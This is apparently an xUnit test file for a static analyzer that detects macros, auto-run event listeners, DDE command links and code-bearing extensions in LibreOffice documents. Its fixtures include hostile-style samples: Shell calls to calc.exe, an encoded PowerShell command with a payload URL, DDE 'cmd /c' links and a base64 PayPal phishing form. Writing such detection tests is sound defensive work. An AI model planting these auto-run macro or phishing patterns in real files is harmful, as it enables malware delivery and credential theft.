using System.IO.Compression;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Documents of LibreOffice, packed (.odt) and in one file (.fodt). A double click opens both, with their macros.</summary>
public sealed class OpenDocumentTests
{
    private const string Namespaces = "xmlns:office=\"urn:oasis:names:tc:opendocument:xmlns:office:1.0\" xmlns:text=\"urn:oasis:names:tc:opendocument:xmlns:text:1.0\" xmlns:table=\"urn:oasis:names:tc:opendocument:xmlns:table:1.0\" xmlns:meta=\"urn:oasis:names:tc:opendocument:xmlns:meta:1.0\" xmlns:script=\"urn:oasis:names:tc:opendocument:xmlns:script:1.0\" xmlns:draw=\"urn:oasis:names:tc:opendocument:xmlns:drawing:1.0\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" xmlns:ooo=\"http://openoffice.org/2004/office\"";
    private const string Code = "Sub Main\n Shell(\"calc.exe\")\nEnd Sub";
    private const string Address = "vnd.sun.star.script:Standard.Module1.Main?language=Basic&amp;location=document";
    private const string Event = "<script:event-listener script:language=\"ooo:script\" script:event-name=\"dom:load\" xlink:href=\"" + Address + "\"/>";

    /// <summary>As LibreOffice writes the version and the build into each file.</summary>
    private const string Generator = "<office:meta><meta:generator>LibreOffice/26.8.3.1$MacOSX_AARCH64 LibreOffice_project/861effc5289d539f15c4c18d1ba8579ffd78728b</meta:generator></office:meta>";

    private static StaticArtifactAnalysisResult Packed(string content, params (string Name, string Text)[] others) =>
        Analyze("a.odt", Zip([("content.xml", $"<office:document-content {Namespaces}>{content}</office:document-content>"), .. others]));

    private static byte[] Zip(params (string Name, string Text)[] parts)
    {
        using var file = new MemoryStream();
        using (var zip = new ZipArchive(file, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, text) in parts)
            {
                using var part = zip.CreateEntry(name).Open();
                part.Write(Encoding.UTF8.GetBytes(text));
            }
        }

        return file.ToArray();
    }

    private static StaticArtifactAnalysisResult Flat(string content) =>
        Analyze("a.fodt", Encoding.UTF8.GetBytes($"<?xml version=\"1.0\"?><office:document {Namespaces}>{Generator}{content}</office:document>"));

    private static StaticArtifactAnalysisResult Analyze(string name, byte[] content) => new StaticArtifactAnalyzer(new IocExtractor()).Analyze(name, content);

    private static string Body(string text) => $"<office:body><office:text><text:p>{text}</text:p></office:text></office:body>";

    private static (string Name, string Text) Module(string code) => ("Basic/Standard/Module1.xml",
        $"<?xml version=\"1.0\"?><!DOCTYPE script:module PUBLIC \"-//OpenOffice.org//DTD OfficeDocument 1.0//EN\" \"module.dtd\"><script:module xmlns:script=\"http://openoffice.org/2000/script\" script:name=\"Module1\" script:language=\"StarBasic\">{code}</script:module>");

    private static string FlatModule(string code) =>
        $"<office:script script:language=\"ooo:Basic\"><ooo:libraries><ooo:library-embedded ooo:name=\"Standard\"><ooo:module ooo:name=\"Module1\"><ooo:source-code>{code}</ooo:source-code></ooo:module></ooo:library-embedded></ooo:libraries></office:script>";

    private static string[] Rules(StaticArtifactAnalysisResult result) => [.. result.MatchedRules.Select(r => r.RuleId).Order(StringComparer.Ordinal)];

    [Fact]
    public void Macro_IsReportedAsInOtherOfficeDocuments()
    {
        string[] macro = ["NL-YARA-014"];
        string[] automatic = ["NL-YARA-003", "NL-YARA-014"];
        var scripts = $"<office:scripts><office:event-listeners>{Event}</office:event-listeners></office:scripts>";

        Assert.Equal(macro, Rules(Packed(Body("Hello"), Module(Code))));
        Assert.Equal(automatic, Rules(Packed(scripts + Body("Hello"), Module(Code))));
        Assert.Equal(automatic, Rules(Packed(scripts + Body("Hello"), ("Scripts/python/a.py", "def main(*a):\n    pass\n"))));
        Assert.Equal(macro, Rules(Packed(Body("Hello"), ("Scripts/python/a.py", "def main(*a):\n    pass\n"))));
        Assert.Equal(macro, Rules(Packed(Body("Hello"), ("Basic/Standard/Module1.bin", "protected"))));
        Assert.Equal(macro, Rules(Flat($"<office:scripts>{FlatModule(Code)}</office:scripts>{Body("Hello")}")));
        Assert.Equal(automatic, Rules(Flat($"<office:scripts>{FlatModule(Code)}<office:event-listeners>{Event}</office:event-listeners></office:scripts>{Body("Hello")}")));
    }

    /// <summary>It can be one of the program itself, so that the document has none.</summary>
    [Theory]
    [InlineData("<text:a xlink:href=\"" + Address + "\">Open</text:a>")]
    [InlineData("<text:a xlink:href=\"macro:///Standard.Module1.Main\">Open</text:a>")]
    [InlineData("<draw:a><office:event-listeners><script:event-listener script:event-name=\"dom:mouseover\" xlink:href=\"vnd.sun.star.script:a.py$main?language=Python&amp;location=share\"/></office:event-listeners></draw:a>")]
    public void LinkThatRunsAMacro_IsReportedWithoutSayingThatItStartsByItself(string link)
    {
        Assert.Equal(["NL-YARA-014"], Rules(Packed(Body(link))));
        Assert.Equal(["NL-YARA-014"], Rules(Flat(Body(link))));
    }

    /// <summary>LibreOffice passes over whatever else is between the lines, and has an older way to name a macro.</summary>
    [Theory]
    [InlineData("<text:p></text:p>", "")]
    [InlineData("", "<z:scripts xmlns:z='urn:z'></z:scripts>")]
    [InlineData("<text:p></text:p>", "<z:scripts xmlns:z='urn:z'></z:scripts>")]
    public void MacroBetweenOtherElements_IsReported(string inCode, string inScripts)
    {
        const string old = "<office:event-listeners><script:event-listener script:language=\"ooo:starbasic\" script:event-name=\"dom:load\" script:macro-name=\"Standard.Module1.Main\"/></office:event-listeners>";

        Assert.Equal(["NL-YARA-003", "NL-YARA-014"], Rules(Flat($"<office:scripts>{FlatModule(Code + inCode)}{inScripts}{old}</office:scripts>{Body("Hello")}")));
        Assert.Equal(["NL-YARA-014"], Rules(Packed(Body($"<draw:a>{old}</draw:a>"))));
    }

    /// <summary>LibreOffice still opens the files of OpenOffice 1, whose elements have other names.</summary>
    [Theory]
    [InlineData("<office:script><script:events>EVENT</script:events></office:script>", "NL-YARA-003")]
    [InlineData("<office:body><office:events>EVENT</office:events></office:body>", "NL-YARA-014")]
    public void MacroInAnOldDocument_IsReported(string place, string rule)
    {
        const string old = "<script:event script:language=\"StarBasic\" script:event-name=\"on-load\" script:location=\"document\" script:macro-name=\"Standard.Module1.Main\"/>";
        var content = $"<office:document-content xmlns:office=\"http://openoffice.org/2000/office\" xmlns:script=\"http://openoffice.org/2000/script\">{place.Replace("EVENT", old, StringComparison.Ordinal)}</office:document-content>";

        Assert.Equal([rule], Rules(Analyze("a.sxw", Zip(("content.xml", content)))));
    }

    /// <summary>A double click installs an extension, and its code then runs with every document. A dictionary has none.</summary>
    [Theory]
    [InlineData("application/vnd.sun.star.uno-component;type=Python", true)]
    [InlineData("application/vnd.sun.star.basic-library", true)]
    [InlineData("application/vnd.sun.star.configuration-data", false)]
    public void ExtensionWithCode_IsReported(string kind, bool hasCode)
    {
        var manifest = $"<manifest:manifest xmlns:manifest=\"http://openoffice.org/2001/manifest\"><manifest:file-entry manifest:media-type=\"{kind}\" manifest:full-path=\"a\"/></manifest:manifest>";

        Assert.Equal(hasCode ? ["NL-YARA-014"] : [], Rules(Analyze("a.oxt", Zip(("META-INF/manifest.xml", manifest), ("en.dic", "rose\ntulip\n")))));
    }

    /// <summary>A list of the parts makes no document of an archive, and a document has no instructions for building a program.</summary>
    [Theory]
    [InlineData("META-INF/manifest.xml", "<manifest xmlns=\"urn:oasis:names:tc:opendocument:xmlns:manifest:1.0\"/>")]
    [InlineData("content.xml", "<content/>")]
    [InlineData("[Content_Types].xml", "<Types/>")]
    public void ProjectInAnArchive_IsNotHiddenByTheListOfADocument(string name, string content)
    {
        const string project = "<Project xmlns=\"http://schemas.microsoft.com/developer/msbuild/2003\"><Target Name=\"a\"><Exec Command=\"calc.exe\"/></Target></Project>";

        var alone = Analyze("a.zip", Zip(("plan.xml", project)));

        Assert.NotEqual(ThreatVerdict.Benign, alone.Verdict);
        Assert.Equal(alone.Verdict, Analyze("a.zip", Zip(("plan.xml", project), (name, content))).Verdict);

        // Nor by something long in front of it
        Assert.NotEqual(ThreatVerdict.Benign, Analyze("a.zip", Zip(("plan.xml", $"<!--{new string(' ', 70_000)}-->{project}"), (name, content))).Verdict);
    }

    /// <summary>What a macro does is found in its code, which is a text in the file.</summary>
    [Fact]
    public void CodeOfAMacro_IsRead()
    {
        const string code = "Sub Main\n Shell(\"powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA\")\n u = \"https://late-payload.sbs/x\"\nEnd Sub";

        Assert.All([Packed(Body("Hello"), Module(code)), Flat($"<office:scripts>{FlatModule(code)}</office:scripts>")], result =>
        {
            Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-001");
            Assert.Contains(result.CarvedIocs, i => i.Value == "https://late-payload.sbs/x");
        });
    }

    /// <summary>LibreOffice puts the pieces together again.</summary>
    [Fact]
    public void CodeInPieces_IsReadAsOne()
    {
        var result = Flat($"<office:scripts>{FlatModule("Shell(\"powershell -e<!-- a -->nc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA\")\nu = \"https://late-pay<![CDATA[load.sbs/x\"]]>")}</office:scripts>{Body("Hello")}");

        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-001");
        Assert.Equal("https://late-payload.sbs/x", Assert.Single(result.CarvedIocs, i => i.Type == IocType.Url).Value);
    }

    [Theory]
    [InlineData("<text:dde-connection-decl office:dde-application=\"cmd\" office:dde-topic=\"/c calc\" office:automatic-update=\"true\"/>")]
    [InlineData("<table:dde-link><office:dde-source office:dde-application=\"cmd\" office:dde-topic=\"/c calc\" office:automatic-update=\"true\"/></table:dde-link>")]
    public void ProgramThatSuppliesAValue_IsReported(string link)
    {
        Assert.Equal(["NL-YARA-020"], Rules(Packed(link)));
        Assert.Equal(["NL-YARA-020"], Rules(Flat(link)));

        // Any prefix can stand for the namespace
        Assert.Equal(["NL-YARA-020"], Rules(Packed($"<a xmlns:o=\"urn:oasis:names:tc:opendocument:xmlns:office:1.0\">{link.Replace("office:", "o:", StringComparison.Ordinal)}</a>")));
    }

    /// <summary>This is how LibreOffice writes cells that come from another document.</summary>
    [Fact]
    public void CellsOfAnotherDocument_AreNoProgram() =>
        Assert.Empty(Rules(Packed("<table:dde-link><office:dde-source office:dde-application=\"soffice\" office:dde-topic=\"/home/ana/plan.ods\" office:dde-item=\"A1\"/></table:dde-link>")));

    [Fact]
    public void FileInAFlatDocument_IsAnalysed()
    {
        var page = Convert.ToBase64String("<html><title>PayPal login</title><form action='https://collect.sign-in.example.net/p'><input type=password></form></html>"u8);

        Assert.Equal(ThreatVerdict.Malicious, Flat(Body($"<draw:object-ole><office:binary-data>{page}</office:binary-data></draw:object-ole>")).Verdict);
    }

    /// <summary>Every document has an empty list of macros or a version, and nothing in it is an indicator.</summary>
    [Fact]
    public void OrdinaryDocument_IsHarmless()
    {
        var link = Body("See <text:a xlink:href=\"https://garden.example.org/a?b=1&amp;c=2\">the plan</text:a>");
        var packed = Packed("<office:scripts/>" + link, ("Basic/Standard/script-lb.xml", "<a/>"), ("Basic/script-lc.xml", "<a/>"), Module(" \n"), ("Configurations2/", ""));
        var flat = Flat("<office:scripts><office:script script:language=\"ooo:Basic\"><ooo:libraries/></office:script></office:scripts>" + link);

        Assert.All([packed, flat], result =>
        {
            Assert.Equal((ThreatVerdict.Benign, 0), (result.Verdict, result.MatchedRules.Count));
            Assert.Equal("https://garden.example.org/a?b=1&c=2", Assert.Single(result.CarvedIocs, i => i.Type == IocType.Url).Value);
            Assert.DoesNotContain(result.CarvedIocs, i => i.Type is IocType.IpAddress or IocType.Sha1);
        });
    }

    [Fact]
    public void TextOfAFlatDocument_HasItsIndicators()
    {
        var found = Flat(Body("Blocked: 8.8.4.4, late-<text:span>payload.sbs</text:span> and d41d8cd98f00b204e9800998ecf8427e")).CarvedIocs;

        Assert.Equal(["8.8.4.4", "d41d8cd98f00b204e9800998ecf8427e", "late-payload.sbs"], found.Select(i => i.Value).Order(StringComparer.Ordinal));
    }

    /// <summary>Each of them is a megabyte when it is unpacked.</summary>
    [Fact]
    public void ManyListsOfParts_AreReadOnce()
    {
        using var file = new MemoryStream();
        using (var zip = new ZipArchive(file, ZipArchiveMode.Create, leaveOpen: true))
        {
            var zeros = new byte[1024 * 1024];
            for (var i = 0; i < 2_000; i++)
            {
                using var part = zip.CreateEntry("META-INF/manifest.xml", CompressionLevel.Fastest).Open();
                part.Write(zeros);
            }
        }

        file.Position = 0;
        using var archive = new ZipArchive(file, ZipArchiveMode.Read);
        var elapsed = TimeLimit.Start();
        Assert.False(OfficeText.IsDocument(archive));
        TimeLimit.Check(elapsed, seconds: 1);
    }

    [Fact]
    public void LineBreakAndTabInAFlatDocument_EndAnIndicator()
    {
        var found = Flat(Body("8.8.4.4<text:tab/>5 days, late-payload.sbs<text:line-break/>Phone, ana@other-payload.sbs<text:s/>Bo")).CarvedIocs.Select(i => i.Value).ToList();

        Assert.Contains("8.8.4.4", found);
        Assert.Contains("late-payload.sbs", found);
        Assert.Contains("ana@other-payload.sbs", found);
    }

    /// <summary>OpenOffice writes an empty file for its key combinations.</summary>
    [Fact]
    public void EmptyPart_IsNoDamage() =>
        Assert.Equal(ThreatVerdict.Benign, Packed(Body("Hello"), ("Configurations2/accelerator/current.xml", "")).Verdict);

    /// <summary>Packages of other programs have a list of their parts and a folder with this name as well.</summary>
    [Theory]
    [InlineData("[Content_Types].xml", "<Types/>")]
    [InlineData("content.xml", "<content/>")]
    public void ScriptsOfAPackage_AreNoMacros(string part, string content) =>
        Assert.Empty(Rules(Analyze("a.nupkg", Zip((part, content), ("Scripts/readme.txt", "Hello")))));
}
